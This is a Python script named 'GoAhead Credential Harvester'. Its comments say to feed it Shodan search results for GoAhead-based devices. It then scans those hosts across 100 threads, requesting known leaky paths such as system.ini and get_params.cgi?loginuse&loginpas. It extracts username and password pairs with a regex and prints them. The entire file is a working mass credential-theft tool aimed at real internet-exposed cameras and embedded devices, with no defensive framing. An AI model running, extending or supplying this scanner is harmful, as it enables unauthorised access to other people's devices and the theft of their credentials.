#!/usr/bin/env python3
#Run with shodan download tests.txt 'http.html_hash:-970138862' --limit 1000
#Then tyoe tests.text | python Shodan-GoAhead.js

import sys
import re
import requests
import warnings
import argparse
from urllib3.exceptions import InsecureRequestWarning
from urllib.parse import urlparse
import concurrent.futures
from datetime import datetime

warnings.filterwarnings("ignore", category=DeprecationWarning)
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

PATHS = [
    "/system.ini", "/system-b.ini", "/factory.ini", "/network.ini",
    "/get_params.cgi?loginuse&loginpas", "/system.ini?loginuse&loginpas",
    "/get_params.cgi", "/login.cgi", "/cgi-bin/login.cgi",
    "/cgi-bin/users.cgi?action=getUsers", "/cgi-bin/admin/getparam.cgi",
    "/cgi-bin/hi3510/param.cgi", "/setup.cgi?next_file=net.htm",
    "/cgi-bin/supervisor/Encoders.cgi",      
    "/cgi-bin/guest/Login.cgi",              
    "/cgi-bin/getparam.cgi",                 
    "/cgi-bin/nobody/Search.cgi",            
]

def parse_args():
    parser = argparse.ArgumentParser(description="GoAhead Credential Harvester")
    parser.add_argument("--threads", type=int, default=100, help="Number of threads")
    parser.add_argument("--timeout", type=float, default=8, help="Timeout per request (seconds)")
    return parser.parse_args()

def normalize_target(line):
    line = line.strip().split()[0].strip()
    if not line: return None, None
    if not line.startswith(("http://", "https://")):
        line = "http://" + line
    parsed = urlparse(line)
    if not parsed.hostname: return None, None
    port = parsed.port or 80
    return f"http://{parsed.hostname}:{port}", f"{parsed.hostname}:{port}"

def extract_creds(content):
    credentials = []
    try:
        if isinstance(content, str):
            content = content.encode('utf-8', errors='ignore')

        pattern = re.compile(b'([a-zA-Z0-9]{0,15}(admin|user|guest|root|viewer|operator|supervisor|tech|service)[a-zA-Z0-9]{0,15})')
        matches = pattern.finditer(content)

        for match in matches:
            username_bytes = match.group(1)
            username = username_bytes.decode('ascii', errors='ignore').strip()

            start = match.end()
            password_bytes = content[start:start + 40]
            pwd_match = re.search(b'[ -~]{3,30}', password_bytes)
            
            if pwd_match:
                password = pwd_match.group().decode('ascii', errors='ignore').strip()
                if password and len(password) > 2 and password.lower() not in {"auth", "true", "false", "null"}:
                    credentials.append((username, password))
    except:
        pass

    return credentials

def check_target(line, args):
    base_url, clean_target = normalize_target(line)
    if not base_url:
        return clean_target, []

    for path in PATHS:
        try:
            r = requests.get(base_url + path, timeout=args.timeout, verify=False, allow_redirects=True,
                             headers={"User-Agent": "Mozilla/5.0"})
            
            if r.status_code == 200:
                creds = extract_creds(r.content)
                if creds:
                    for user, pwd in creds:
                        print(f"{clean_target} - {user}:{pwd}")
                    return clean_target, creds
                elif "admin" in r.text.lower() or "password" in r.text.lower():
                    print(f"{clean_target} - Possible leak")
                    return clean_target, [("admin", "???")]
        except:
            continue
    return clean_target, []

if __name__ == "__main__":
    args = parse_args()
    print(f"[*]Running", file=sys.stderr)

    with concurrent.futures.ThreadPoolExecutor(max_workers=args.threads) as executor:
        executor.map(lambda line: check_target(line, args), sys.stdin)
